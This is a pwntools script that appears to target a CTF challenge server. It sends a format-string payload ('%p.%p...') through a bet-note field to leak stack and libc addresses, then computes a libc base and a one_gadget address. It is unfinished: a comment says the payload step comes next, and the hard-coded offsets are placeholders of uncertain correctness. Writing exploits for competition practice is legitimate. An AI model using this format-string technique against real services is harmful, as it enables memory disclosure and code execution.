from pwn import *
import re

HOST = "ctf.compfest.id"
PORT = 7001

def connect():
    return remote(HOST, PORT)

def leak_addresses(conn):
    conn.recvuntil(b'>> ')
    conn.sendline(b'1')  # Raise
    conn.recvuntil(b'Seat number: ')
    conn.sendline(b'1')
    conn.recvuntil(b'Raise amount: ')
    conn.sendline(b'20')
    conn.recvuntil(b'Add a note for this bet: ')
    conn.sendline(b'%p.%p.%p.%p.%p.%p')
    
    conn.recvuntil(b'>> ')
    conn.sendline(b'2')  # Peek
    conn.recvuntil(b'Seat number: ')
    conn.sendline(b'1')

    # Read multiple lines after peek, looking for leak
    leak_data = b""
    for _ in range(5):  # read up to 5 lines
        line = conn.recvline()
        leak_data += line
        if b"0x" in line:
            break

    leak_data = leak_data.decode(errors='ignore')
    hex_addresses = re.findall(r'0x[0-9a-fA-F]+', leak_data)

    if len(hex_addresses) < 2:
        log.warn(f"[-] Could not find enough hex addresses, got: {hex_addresses}")
        return None, None

    stack_leak = int(hex_addresses[0], 16)
    libc_leak  = int(hex_addresses[-1], 16)
    return stack_leak, libc_leak

def main():
    conn = connect()
    stack_leak, libc_leak = leak_addresses(conn)

    if stack_leak is None or libc_leak is None:
        log.error("[-] Failed to parse leak, exiting")

    log.info(f"[+] Stack leak: {hex(stack_leak)}")
    log.info(f"[+] Libc leak: {hex(libc_leak)}")

    # Example calculation (adjust offsets based on your libc)
    libc_base = libc_leak - 0x1a9ded70
    one_gadget = libc_base + 0x552f5
    log.info(f"[+] Calculated libc base: {hex(libc_base)}")
    log.info(f"[+] Using one_gadget: {hex(one_gadget)}")

    # Here you would continue with payload / padding etc.

if __name__ == "__main__":
    main()
